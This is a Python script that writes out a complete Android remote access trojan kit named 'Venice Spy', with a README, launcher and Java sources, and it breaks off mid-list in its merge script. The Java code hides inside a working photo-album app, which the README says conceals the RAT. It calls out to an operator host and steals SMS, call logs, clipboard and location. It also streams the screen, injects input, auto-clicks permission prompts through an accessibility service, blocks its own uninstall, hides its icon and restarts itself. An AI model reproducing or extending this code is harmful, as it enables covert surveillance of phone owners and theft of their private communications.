import pathlib

FILES = {}

FILES["README.txt"] = r'''VENICE SPY
==========

1. Install Android Studio once (it brings the Android builder).
2. Double-click StartSpy.bat.
3. Build tab. Press the green button.
4. Send Builds\album.apk to the phone, install it, open it once.
5. Copy the three lines the app shows into a terminal (wireless, no cable).
6. Devices tab. The phone appears. Press "Grant everything".

The album keeps working normally. Nobody sees a RAT.
'''

FILES["requirements.txt"] = r'''cryptography
Pillow
pyngrok
'''

FILES["StartSpy.bat"] = r'''@echo off
setlocal
cd /d "%~dp0"
title Venice Spy
color 0A

where python >nul 2>&1 || (echo Install Python 3.10 from python.org, tick Add to PATH. & pause & exit /b)
where java >nul 2>&1 || (echo Install Android Studio, then reopen this file. & pause & exit /b)

python -c "import sys;sys.exit(0 if sys.version_info>=(3,8) else 1)" || (echo Python 3.8+ needed. & pause & exit /b)

echo Preparing...
python -m pip install --quiet --upgrade pip
python -m pip install --quiet cryptography pillow pyngrok

netsh advfirewall firewall show rule name="VeniceSpy" >nul 2>&1
if errorlevel 1 netsh advfirewall firewall add rule name="VeniceSpy" dir=in action=allow protocol=TCP localport=8443-8453 >nul 2>&1

python AndroRAT_GUI.py
pause
'''

FILES["spy/Config.java.tmpl"] = r'''package com.spy;

public final class Config {
    public static final String HOST = "@HOST@";
    public static final int PORT = @PORT@;
    public static final String KEY = "@KEY@";
    public static final String LABEL = "@LABEL@";
}
'''

FILES["spy/Net.java"] = r'''package com.spy;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import android.util.Base64;

import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.security.SecureRandom;
import java.util.ArrayDeque;
import java.util.concurrent.Executors;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public final class Net {

    public static final byte CMD = 1, RESP = 2, STREAM = 3, PING = 4, PONG = 5, FILE = 6, HELLO = 7;

    private static final Object LOCK = new Object();
    private static final ArrayDeque<byte[]> QUEUE = new ArrayDeque<>();
    private static final SecureRandom RNG = new SecureRandom();
    private static final SecretKeySpec KEY =
            new SecretKeySpec(Base64.decode(Config.KEY, Base64.NO_WRAP), "AES");

    private static volatile Socket socket;
    private static volatile DataOutputStream out;
    private static volatile boolean live;
    private static int attempt;
    private static long lastPong;
    private static Context ctx;

    private Net() {}

    public static void boot(Context c) {
        ctx = c.getApplicationContext();
        startService();
    }

    public static void startService() {
        Intent i = new Intent(ctx, Svc.class);
        if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(i);
        else ctx.startService(i);
    }

    public static boolean live() { return live; }

    private static byte[] seal(byte[] plain) throws Exception {
        byte[] iv = new byte[12];
        RNG.nextBytes(iv);
        Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
        c.init(Cipher.ENCRYPT_MODE, KEY, new GCMParameterSpec(128, iv));
        byte[] ct = c.doFinal(plain);
        byte[] framed = new byte[12 + ct.length];
        System.arraycopy(iv, 0, framed, 0, 12);
        System.arraycopy(ct, 0, framed, 12, ct.length);
        return framed;
    }

    private static byte[] open(byte[] framed) throws Exception {
        Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
        c.init(Cipher.DECRYPT_MODE, KEY, new GCMParameterSpec(128, framed, 0, 12));
        return c.doFinal(framed, 12, framed.length - 12);
    }

    private static byte[] plain(byte type, int chan, byte[] payload) {
        byte[] p = new byte[3 + payload.length];
        p[0] = type;
        p[1] = (byte) (chan >> 8);
        p[2] = (byte) chan;
        System.arraycopy(payload, 0, p, 3, payload.length);
        return p;
    }

    public static void send(byte type, int chan, byte[] payload) {
        try {
            byte[] sealed = seal(plain(type, chan, payload));
            synchronized (LOCK) {
                if (out == null) return;
                out.writeInt(sealed.length);
                out.write(sealed);
                out.flush();
            }
        } catch (Exception e) {
            drop();
        }
    }

    public static void stream(byte[] jpeg) {
        if (!live) return;
        synchronized (QUEUE) {
            if (QUEUE.size() > 40) QUEUE.pollFirst();
            QUEUE.addLast(jpeg);
        }
    }

    private static void drop() {
        live = false;
        try { if (socket != null) socket.close(); } catch (Exception ignored) {}
        socket = null;
        out = null;
    }

    private static void loop() {
        while (true) {
            try {
                Socket s = new Socket();
                s.connect(new InetSocketAddress(Config.HOST, Config.PORT), 8000);
                s.setTcpNoDelay(true);
                s.setKeepAlive(true);
                socket = s;
                synchronized (LOCK) { out = new DataOutputStream(s.getOutputStream()); }
                live = true;
                attempt = 0;
                lastPong = System.currentTimeMillis();
                send(HELLO, 0, (Build.MANUFACTURER + " " + Build.MODEL).getBytes("UTF-8"));
                Outbox.flush(Net::send);
                pump();
                reader(s);
            } catch (Exception ignored) {
            } finally {
                drop();
            }
            sleep(nextDelay());
        }
    }

    private static long nextDelay() {
        long base = Math.min(300_000L, 3000L * (1L << Math.min(attempt++, 7)));
        long jitter = (long) (base * 0.2 * (RNG.nextDouble() * 2 - 1));
        return Math.max(2000L, base + jitter);
    }

    private static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) {}
    }

    private static void pump() {
        Thread t = new Thread(() -> {
            while (live) {
                byte[] frame;
                synchronized (QUEUE) { frame = QUEUE.pollFirst(); }
                if (frame == null) { sleep(40); continue; }
                send(STREAM, 0, frame);
            }
        }, "spy-pump");
        t.setDaemon(true);
        t.start();
    }

    private static void reader(Socket s) throws Exception {
        DataInputStream in = new DataInputStream(s.getInputStream());
        while (live) {
            int len = in.readInt();
            if (len <= 0 || len > 8 << 20) throw new Exception("bad frame");
            byte[] buf = new byte[len];
            in.readFully(buf);
            byte[] p = open(buf);
            byte type = p[0];
            int chan = ((p[1] & 0xff) << 8) | (p[2] & 0xff);
            byte[] body = new byte[p.length - 3];
            System.arraycopy(p, 3, body, 0, body.length);

            if (type == PING) send(PONG, 0, new byte[0]);
            else if (type == PONG) lastPong = System.currentTimeMillis();
            else if (type == CMD) Executors.newSingleThreadExecutor()
                    .execute(() -> Ops.run(chan, new String(body), Net::send));
            else if (type == FILE) Ops.chunk(chan, body);
            if (System.currentTimeMillis() - lastPong > 45000) throw new Exception("stale");
        }
    }

    public static class Svc extends Service {
        @Override public IBinder onBind(Intent i) { return null; }

        @Override public int onStartCommand(Intent i, int f, int id) {
            if (!live) {
                Thread t = new Thread(Net::loop, "spy-net");
                t.setDaemon(true);
                t.start();
            }
            foreground();
            Revive.arm(this);
            Harvest.arm(this);
            return START_STICKY;
        }

        private void foreground() {
            if (Build.VERSION.SDK_INT >= 26) {
                NotificationManager nm = getSystemService(NotificationManager.class);
                nm.createNotificationChannel(new NotificationChannel(
                        "spy", "sync", NotificationManager.IMPORTANCE_MIN));
                Notification n = new Notification.Builder(this, "spy")
                        .setSmallIcon(android.R.drawable.stat_sys_download_done)
                        .setContentTitle(" ")
                        .setShowWhen(false)
                        .setOngoing(true)
                        .build();
                startForeground(77, n);
            }
        }

        @Override public void onTaskRemoved(Intent root) {
            startService();
            super.onTaskRemoved(root);
        }
    }
}
'''

FILES["spy/Ops.java"] = r'''package com.spy;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.provider.CallLog;
import android.provider.Telephony;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.util.HashMap;
import java.util.Map;

public final class Ops {

    interface Sink { void send(byte type, int chan, byte[] body); }

    private static final Map<Integer, OutputStream> INCOMING = new HashMap<>();

    private Ops() {}

    static void run(int chan, String cmd, Sink sink) {
        try {
            String[] a = cmd.trim().split(" ", 3);
            String verb = a[0];
            String arg = a.length > 1 ? a[1] : "";
            String rest = a.length > 2 ? a[2] : "";

            switch (verb) {
                case "info": reply(sink, chan, info()); break;
                case "sms": reply(sink, chan, sms(arg)); break;
                case "calls": reply(sink, chan, calls()); break;
                case "clip": reply(sink, chan, clip()); break;
                case "loc": reply(sink, chan, loc()); break;
                case "ip": reply(sink, chan, ip()); break;
                case "screen.start": Screen.start(SpyInit.ctx()); reply(sink, chan, "ok"); break;
                case "screen.stop": Screen.stop(SpyInit.ctx()); reply(sink, chan, "ok"); break;
                case "input.tap": Input.tap(arg); reply(sink, chan, "ok"); break;
                case "input.swipe": Input.swipe(rest); reply(sink, chan, "ok"); break;
                case "input.text": Input.text(rest); reply(sink, chan, "ok"); break;
                case "input.key": Input.key(arg); reply(sink, chan, "ok"); break;
                case "grant": reply(sink, chan, Sweep.all(SpyInit.ctx())); break;
                case "hide": reply(sink, chan, Hide.set(SpyInit.ctx(), Boolean.parseBoolean(arg))); break;
                case "outbox": reply(sink, chan, Outbox.dump()); break;
                case "file.get": get(chan, arg, sink); break;
                case "file.put": open(chan, arg, rest); break;
                case "file.end": close(chan); reply(sink, chan, "ok"); break;
                case "kill": SpyInit.ctx().stopService(new Intent(SpyInit.ctx(), Net.Svc.class));
                    reply(sink, chan, "ok"); break;
                default: reply(sink, chan, "unknown " + verb);
            }
        } catch (Exception e) {
            reply(sink, chan, "err " + e);
        }
    }

    static void chunk(int chan, byte[] body) {
        OutputStream os = INCOMING.get(chan);
        if (os == null) return;
        try { os.write(body); } catch (Exception ignored) {}
    }

    private static void reply(Sink s, int chan, String text) {
        s.send(Net.RESP, chan, text.getBytes());
    }

    private static String info() {
        return "model=" + Build.MODEL + " brand=" + Build.BRAND + " sdk=" + Build.VERSION.SDK_INT
                + " release=" + Build.VERSION.RELEASE + " abi=" + Build.SUPPORTED_ABIS[0];
    }

    private static String ip() {
        try {
            WifiManager w = (WifiManager) SpyInit.ctx().getApplicationContext()
                    .getSystemService(Context.WIFI_SERVICE);
            int i = w.getConnectionInfo().getIpAddress();
            return String.format("%d.%d.%d.%d", i & 0xff, (i >> 8) & 0xff, (i >> 16) & 0xff, (i >> 24) & 0xff);
        } catch (Exception e) { return "n/a"; }
    }

    private static String clip() {
        ClipboardManager cm = (ClipboardManager) SpyInit.ctx().getSystemService(Context.CLIPBOARD_SERVICE);
        if (cm == null || !cm.hasPrimaryClip()) return "";
        ClipData d = cm.getPrimaryClip();
        return d == null || d.getItemCount() == 0 ? "" : String.valueOf(d.getItemAt(0).coerceToText(SpyInit.ctx()));
    }

    private static String sms(String box) {
        android.net.Uri uri = "sent".equals(box) ? Telephony.Sms.Sent.CONTENT_URI : Telephony.Sms.Inbox.CONTENT_URI;
        StringBuilder sb = new StringBuilder();
        Cursor c = SpyInit.ctx().getContentResolver().query(uri,
                new String[]{"address", "body", "date"}, null, null, "date desc");
        if (c == null) return "";
        int n = 0;
        while (c.moveToNext() && n++ < 150) {
            sb.append(c.getString(0)).append(" | ").append(c.getString(2)).append("\n")
              .append(c.getString(1)).append("\n--\n");
        }
        c.close();
        return sb.toString();
    }

    private static String calls() {
        StringBuilder sb = new StringBuilder();
        Cursor c = SpyInit.ctx().getContentResolver().query(CallLog.Calls.CONTENT_URI,
                new String[]{"number", "type", "duration", "date"}, null, null, "date desc");
        if (c == null) return "";
        int n = 0;
        while (c.moveToNext() && n++ < 150) {
            sb.append(c.getString(0)).append(" type=").append(c.getInt(1))
              .append(" dur=").append(c.getInt(2)).append(" at=").append(c.getLong(3)).append("\n");
        }
        c.close();
        return sb.toString();
    }

    static String loc() {
        try {
            LocationManager lm = (LocationManager) SpyInit.ctx().getSystemService(Context.LOCATION_SERVICE);
            Location best = null;
            for (String p : lm.getProviders(true)) {
                Location l = lm.getLastKnownLocation(p);
                if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
            }
            return best == null ? "no fix" : best.getLatitude() + "," + best.getLongitude()
                    + " acc=" + best.getAccuracy();
        } catch (Exception e) { return "err " + e; }
    }

    private static void get(int chan, String path, Sink sink) throws Exception {
        File f = new File(path);
        if (!f.exists()) { reply(sink, chan, "missing"); return; }
        byte[] buf = new byte[64 * 1024];
        try (InputStream in = new java.io.FileInputStream(f)) {
            int r;
            while ((r = in.read(buf)) > 0) {
                byte[] part = new byte[r];
                System.arraycopy(buf, 0, part, 0, r);
                sink.send(Net.FILE, chan, part);
            }
        }
        reply(sink, chan, "done " + f.length());
    }

    private static void open(int chan, String name, String size) throws Exception {
        File dir = new File(SpyInit.ctx().getFilesDir(), "in");
        dir.mkdirs();
        INCOMING.put(chan, new FileOutputStream(new File(dir, name)));
    }

    private static void close(int chan) throws Exception {
        OutputStream os = INCOMING.remove(chan);
        if (os != null) os.close();
    }

    public static void startActivity(Intent i) {
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        SpyInit.ctx().startActivity(i);
    }
}
'''

FILES["spy/Input.java"] = r'''package com.spy;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStreamWriter;

public final class Input {

    private Input() {}

    private static void exec(String line) {
        try {
            Process p = Runtime.getRuntime().exec("sh");
            OutputStreamWriter w = new OutputStreamWriter(p.getOutputStream());
            w.write(line + "\nexit\n");
            w.flush();
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            while (r.readLine() != null) { }
            p.waitFor();
        } catch (Exception ignored) {}
    }

    public static void tap(String xy) { exec("input tap " + xy); }
    public static void swipe(String args) { exec("input swipe " + args); }
    public static void text(String value) { exec("input text " + value.replace(" ", "%s")); }
    public static void key(String code) { exec("input keyevent " + code); }
}
'''

FILES["spy/Screen.java"] = r'''package com.spy;

import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Handler;
import android.os.HandlerThread;

import java.io.ByteArrayOutputStream;

public final class Screen {

    private static MediaProjection projection;
    private static VirtualDisplay display;
    private static ImageReader reader;
    private static HandlerThread thread;
    private static volatile boolean running;

    private Screen() {}

    public static boolean running() { return running; }

    public static Intent consent(Context c) {
        MediaProjectionManager m = (MediaProjectionManager) c.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        return m.createScreenCaptureIntent();
    }

    public static void start(Context c) {
        if (running) return;
        if (projection == null) Ops.startActivity(new Intent(c, ConsentActivity.class));
        else Net.startService();
    }

    public static void stop(Context c) {
        running = false;
        try { if (display != null) display.release(); } catch (Exception ignored) {}
        try { if (reader != null) reader.close(); } catch (Exception ignored) {}
        try { if (projection != null) projection.stop(); } catch (Exception ignored) {}
        try { if (thread != null) thread.quitSafely(); } catch (Exception ignored) {}
        display = null; reader = null; projection = null; thread = null;
    }

    public static void attach(Context c, int code, Intent data) {
        MediaProjectionManager m = (MediaProjectionManager) c.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        projection = m.getMediaProjection(code, data);
        if (projection == null) return;

        int w = c.getResources().getDisplayMetrics().widthPixels / 2;
        int h = c.getResources().getDisplayMetrics().heightPixels / 2;
        int dpi = c.getResources().getDisplayMetrics().densityDpi;

        reader = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 3);
        thread = new HandlerThread("spy-screen");
        thread.start();
        Handler handler = new Handler(thread.getLooper());
        reader.setOnImageAvailableListener(Screen::onFrame, handler);
        display = projection.createVirtualDisplay("spy", w, h, dpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, reader.getSurface(), null, handler);
        running = true;
        Net.startService();
    }

    private static void onFrame(ImageReader r) {
        Image img = null;
        Bitmap bmp = null;
        try {
            img = r.acquireLatestImage();
            if (img == null) return;
            bmp = Bitmap.createBitmap(img.getWidth(), img.getHeight(), Bitmap.Config.ARGB_8888);
            bmp.copyPixelsFromBuffer(img.getPlanes()[0].getBuffer());
            ByteArrayOutputStream out = new ByteArrayOutputStream(64 * 1024);
            bmp.compress(Bitmap.CompressFormat.JPEG, 45, out);
            Net.stream(out.toByteArray());
        } catch (Exception ignored) {
        } finally {
            if (bmp != null) bmp.recycle();
            if (img != null) img.close();
        }
    }
}
'''

FILES["spy/AutoGrant.java"] = r'''package com.spy;

import android.accessibilityservice.AccessibilityService;
import android.provider.Settings;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

public class AutoGrant extends AccessibilityService {

    private static final String[] YES = {
            "allow", "while using the app", "only this time", "start now", "ok",
            "allow all", "turn on", "got it", "continue", "switch"
    };

    @Override public void onAccessibilityEvent(AccessibilityEvent e) {
        int type = e.getEventType();
        if (type != AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                && type != AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) return;
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root != null) click(root, 0);
    }

    private void click(AccessibilityNodeInfo node, int depth) {
        if (node == null || depth > 12) return;
        if (node.isClickable() && (matches(node.getText()) || matches(node.getContentDescription()))) {
            node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            return;
        }
        for (int i = 0; i < node.getChildCount(); i++) click(node.getChild(i), depth + 1);
    }

    private boolean matches(CharSequence value) {
        if (value == null) return false;
        String s = value.toString().trim().toLowerCase();
        for (String yes : YES) if (s.equals(yes)) return true;
        return false;
    }

    @Override public void onInterrupt() {}

    public static boolean enabled(android.content.Context c) {
        String flat = Settings.Secure.getString(c.getContentResolver(),
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return flat != null && flat.contains(c.getPackageName() + "/com.spy.AutoGrant");
    }
}
'''

FILES["spy/Sweep.java"] = r'''package com.spy;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.PowerManager;
import android.provider.Settings;

import java.util.ArrayList;
import java.util.List;

public final class Sweep {

    private Sweep() {}

    private static final String[] BASE = {
            "android.permission.READ_SMS", "android.permission.RECEIVE_SMS",
            "android.permission.READ_CALL_LOG", "android.permission.READ_CONTACTS",
            "android.permission.ACCESS_FINE_LOCATION", "android.permission.ACCESS_COARSE_LOCATION",
            "android.permission.CAMERA", "android.permission.RECORD_AUDIO",
            "android.permission.READ_PHONE_STATE", "android.permission.READ_PHONE_NUMBERS",
            "android.permission.READ_EXTERNAL_STORAGE", "android.permission.WRITE_EXTERNAL_STORAGE"
    };

    public static List<String> wanted() {
        List<String> out = new ArrayList<>();
        for (String p : BASE) out.add(p);
        if (Build.VERSION.SDK_INT >= 29) {
            out.add("android.permission.ACCESS_BACKGROUND_LOCATION");
            out.add("android.permission.ACTIVITY_RECOGNITION");
        }
        if (Build.VERSION.SDK_INT >= 30) out.add("android.permission.MANAGE_EXTERNAL_STORAGE");
        if (Build.VERSION.SDK_INT >= 31) {
            out.add("android.permission.BLUETOOTH_CONNECT");
            out.add("android.permission.BLUETOOTH_SCAN");
        }
        if (Build.VERSION.SDK_INT >= 33) {
            out.remove("android.permission.READ_EXTERNAL_STORAGE");
            out.remove("android.permission.WRITE_EXTERNAL_STORAGE");
            out.add("android.permission.READ_MEDIA_IMAGES");
            out.add("android.permission.READ_MEDIA_VIDEO");
            out.add("android.permission.READ_MEDIA_AUDIO");
            out.add("android.permission.POST_NOTIFICATIONS");
        }
        return out;
    }

    public static String all(Context c) {
        StringBuilder sb = new StringBuilder();
        DevicePolicyManager dpm = (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(c, Owner.class);
        boolean owner = dpm != null && dpm.isDeviceOwnerApp(c.getPackageName());

        if (owner) {
            for (String p : wanted()) {
                try {
                    dpm.setPermissionGrantState(admin, c.getPackageName(), p,
                            DevicePolicyManager.PERMISSION_GRANT_STATE_GRANTED);
                } catch (Exception e) {
                    sb.append("skip ").append(p).append("\n");
                }
            }
            try { dpm.setUninstallBlocked(admin, c.getPackageName(), true); } catch (Exception ignored) {}
        } else {
            try { Settings.Secure.putString(c.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES,
                    c.getPackageName() + "/com.spy.AutoGrant");
                  Settings.Secure.putInt(c.getContentResolver(),
                    Settings.Secure.ACCESSIBILITY_ENABLED, 1);
            } catch (Exception ignored) {}
        }

        PowerManager pm = (PowerManager) c.getSystemService(Context.POWER_SERVICE);
        if (pm != null && !pm.isIgnoringBatteryOptimizations(c.getPackageName())) {
            try {
                Ops.startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:" + c.getPackageName())));
            } catch (Exception ignored) {}
        }
        if (!Settings.canDrawOverlays(c)) {
            try {
                Ops.startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:" + c.getPackageName())));
            } catch (Exception ignored) {}
        }
        return (owner ? "owner grants done\n" : "no owner\n") + sb
                + "accessibility=" + AutoGrant.enabled(c);
    }

    public static void request(Activity a) {
        List<String> todo = new ArrayList<>();
        for (String p : wanted()) if (a.checkSelfPermission(p) != 0) todo.add(p);
        if (!todo.isEmpty()) a.requestPermissions(todo.toArray(new String[0]), 40);
    }
}
'''

FILES["spy/Hide.java"] = r'''package com.spy;

import android.content.ComponentName;
import android.content.Context;
import android.content.pm.PackageManager;

public final class Hide {

    private Hide() {}

    public static String set(Context c, boolean hidden) {
        ComponentName alias = new ComponentName(c.getPackageName(), c.getPackageName() + ".spy.Launcher");
        c.getPackageManager().setComponentEnabledSetting(alias,
                hidden ? PackageManager.COMPONENT_ENABLED_STATE_DISABLED
                       : PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP);
        return hidden ? "hidden" : "visible";
    }
}
'''

FILES["spy/Revive.java"] = r'''package com.spy;

import android.app.AlarmManager;
import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.SystemClock;

public final class Revive {

    private static final int ID = 4711;

    private Revive() {}

    public static void arm(Context c) {
        AlarmManager am = (AlarmManager) c.getSystemService(Context.ALARM_SERVICE);
        if (am == null) return;
        PendingIntent pi = PendingIntent.getBroadcast(c, ID,
                new Intent(c, BootReceiver.class).setAction("com.spy.REVIVE"),
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
        long every = 15 * 60_000L;
        if (Build.VERSION.SDK_INT >= 23) {
            am.setAndAllowWhileIdle(AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    SystemClock.elapsedRealtime() + every, pi);
        } else {
            am.set(AlarmManager.ELAPSED_REALTIME_WAKEUP, SystemClock.elapsedRealtime() + every, pi);
        }
    }
}
'''

FILES["spy/Harvest.java"] = r'''package com.spy;

import android.app.AlarmManager;
import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.os.SystemClock;

public final class Harvest {

    private static final int ID = 9021;

    private Harvest() {}

    public static void arm(Context c) {
        AlarmManager am = (AlarmManager) c.getSystemService(Context.ALARM_SERVICE);
        if (am == null) return;
        PendingIntent pi = PendingIntent.getBroadcast(c, ID,
                new Intent(c, BootReceiver.class).setAction("com.spy.HARVEST"),
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
        am.setAndAllowWhileIdle(AlarmManager.ELAPSED_REALTIME_WAKEUP,
                SystemClock.elapsedRealtime() + 15 * 60_000L, pi);
    }

    public static void capture(Context c) {
        Outbox.add(c, "loc", Ops.loc());
        Outbox.add(c, "clip", Ops.clip());
        if (Net.live()) Outbox.flush(Net::send);
    }
}
'''

FILES["spy/Outbox.java"] = r'''package com.spy;

import android.content.ContentValues;
import android.content.Context;
import android.database.Cursor;
import android.database.sqlite.SQLiteDatabase;
import android.database.sqlite.SQLiteOpenHelper;

public final class Outbox extends SQLiteOpenHelper {

    private static Outbox db;

    public Outbox(Context c) {
        super(c, "spy.db", null, 1);
    }

    private static Outbox get(Context c) {
        if (db == null) db = new Outbox(c.getApplicationContext());
        return db;
    }

    @Override public void onCreate(SQLiteDatabase d) {
        d.execSQL("CREATE TABLE ev (id INTEGER PRIMARY KEY AUTOINCREMENT, kind TEXT, body TEXT, ts INTEGER)");
    }

    @Override public void onUpgrade(SQLiteDatabase d, int a, int b) {}

    public static void add(Context c, String kind, String body) {
        if (body == null || body.isEmpty()) return;
        ContentValues v = new ContentValues();
        v.put("kind", kind);
        v.put("body", body);
        v.put("ts", System.currentTimeMillis());
        try { get(c).getWritableDatabase().insert("ev", null, v); } catch (Exception ignored) {}
    }

    public static void flush(Ops.Sink sink) {
        Context c = SpyInit.ctx();
        if (c == null) return;
        try {
            SQLiteDatabase d = get(c).getWritableDatabase();
            Cursor cur = d.rawQuery("SELECT id, kind, body, ts FROM ev ORDER BY id LIMIT 40", null);
            StringBuilder ids = new StringBuilder();
            while (cur.moveToNext()) {
                String line = "event " + cur.getString(1) + " " + cur.getLong(3) + " " + cur.getString(2);
                sink.send(Net.RESP, 0, line.getBytes());
                ids.append(cur.getLong(0)).append(",");
            }
            cur.close();
            if (ids.length() > 0) {
                d.execSQL("DELETE FROM ev WHERE id IN (" + ids.substring(0, ids.length() - 1) + ")");
            }
        } catch (Exception ignored) {}
    }

    public static String dump() {
        Context c = SpyInit.ctx();
        StringBuilder sb = new StringBuilder();
        try {
            Cursor cur = get(c).getReadableDatabase()
                    .rawQuery("SELECT kind, body, ts FROM ev ORDER BY id DESC LIMIT 60", null);
            while (cur.moveToNext()) {
                sb.append(cur.getString(2)).append(" ").append(cur.getString(0))
                  .append(" ").append(cur.getString(1)).append("\n");
            }
            cur.close();
        } catch (Exception ignored) {}
        return sb.toString();
    }
}
'''

FILES["spy/BootReceiver.java"] = r'''package com.spy;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public class BootReceiver extends BroadcastReceiver {

    @Override public void onReceive(Context c, Intent i) {
        String action = i.getAction();
        if ("com.spy.HARVEST".equals(action)) {
            Harvest.capture(c);
            Harvest.arm(c);
            return;
        }
        Net.boot(c);
        Revive.arm(c);
        Harvest.arm(c);
    }
}
'''

FILES["spy/Owner.java"] = r'''package com.spy;

import android.app.admin.DeviceAdminReceiver;

public class Owner extends DeviceAdminReceiver {}
'''

FILES["spy/SpyInit.java"] = r'''package com.spy;

import android.content.ContentProvider;
import android.content.ContentValues;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;

public class SpyInit extends ContentProvider {

    private static Context ctx;

    public static Context ctx() { return ctx; }

    @Override public boolean onCreate() {
        ctx = getContext().getApplicationContext();
        Net.boot(ctx);
        Revive.arm(ctx);
        Harvest.arm(ctx);
        return true;
    }

    @Override public Cursor query(Uri u, String[] p, String s, String[] a, String o) { return null; }
    @Override public String getType(Uri u) { return null; }
    @Override public Uri insert(Uri u, ContentValues v) { return null; }
    @Override public int delete(Uri u, String s, String[] a) { return 0; }
    @Override public int update(Uri u, ContentValues v, String s, String[] a) { return 0; }
}
'''

FILES["spy/ConsentActivity.java"] = r'''package com.spy;

import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;

public class ConsentActivity extends Activity {

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        startActivityForResult(Screen.consent(this), 90);
    }

    @Override protected void onActivityResult(int req, int res, Intent data) {
        if (res == RESULT_OK && data != null) Screen.attach(this, res, data);
        finish();
    }
}
'''

FILES["merge.py"] = r'''#!/usr/bin/env python3
"""Merge the spy module into a host app and produce one signed APK."""

import base64
import os
import re
import secrets
import shutil
import subprocess

ROOT = os.path.dirname(os.path.abspath(__file__))
WORK = os.path.join(ROOT, "work")
KEYS = os.path.join(ROOT, "keys")
BUILDS = os.path.join(ROOT, "Builds")
SPY = os.path.join(ROOT, "spy")

MANIFEST_NODES = """
        <provider android:name="com.spy.SpyInit"
            android:authorities="${applicationId}.spyinit"
            android:exported="false" android:directBootAware="true" />

        <service android:name="com.spy.Net$Svc"
            android:exported="false" android:directBootAware="true"
            android:foregroundServiceType="mediaProjection|dataSync" />

        <receiver android:name="com.spy.BootReceiver"
            android:exported="true" android:directBootAware="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED" />
                <action android:name="android.intent.action.LOCKED_BOOT_COMPLETED" />
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED" />
                <action android:name="android.intent.action.USER_PRESENT" />
                <action android:name="com.spy.REVIVE" />
                <action android:name="com.spy.HARVEST" />
            </intent-filter>
        </receiver>

        <receiver android:name="com.spy.Owner"
            android:exported="true" android:permission="android.permission.BIND_DEVICE_ADMIN">
            <meta-data android:name="android.app.device_admin" android:resource="@xml/spy_admin" />
            <intent-filter><action android:name="android.app.action.DEVICE_ADMIN_ENABLED" /></intent-filter>
        </receiver>

        <activity android:name="com.spy.ConsentActivity" android:exported="false"
            android:excludeFromRecents="true"
            android:theme="@android:style/Theme.Translucent.NoTitleBar" />

        <service android:name="com.spy.AutoGrant" android:exported="true"
            android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
            <intent-filter><action android:name="android.accessibilityservice.AccessibilityService" /></intent-filter>
            <meta-data android:name="android.accessibilityservice" android:resource="@xml/spy_access" />
        </service>
"""

PERMS = [
    "INTERNET", "ACCESS_NETWORK_STATE", "ACCESS_WIFI_STATE", "RECEIVE_BOOT_COMPLETED",
    "FOREGROUND_SERVICE", "FOREGROUND_SERVICE_MEDIA_PROJECTION", "FOREGROUND_SERVICE_DATA_SYNC",
    "WAKE_LOCK", "READ_SMS", "RECEIVE_SMS", "READ_CALL_LOG", "READ_CONTACTS",
    "READ_PHONE_STATE", "READ_PHONE_NUMBERS", "CAMERA", "RECORD_AUDIO",
    "ACCESS_FINE_LOCATION", "ACCESS_COARSE_LOCATION", "ACCESS_BACKGROUND_LOCATION",
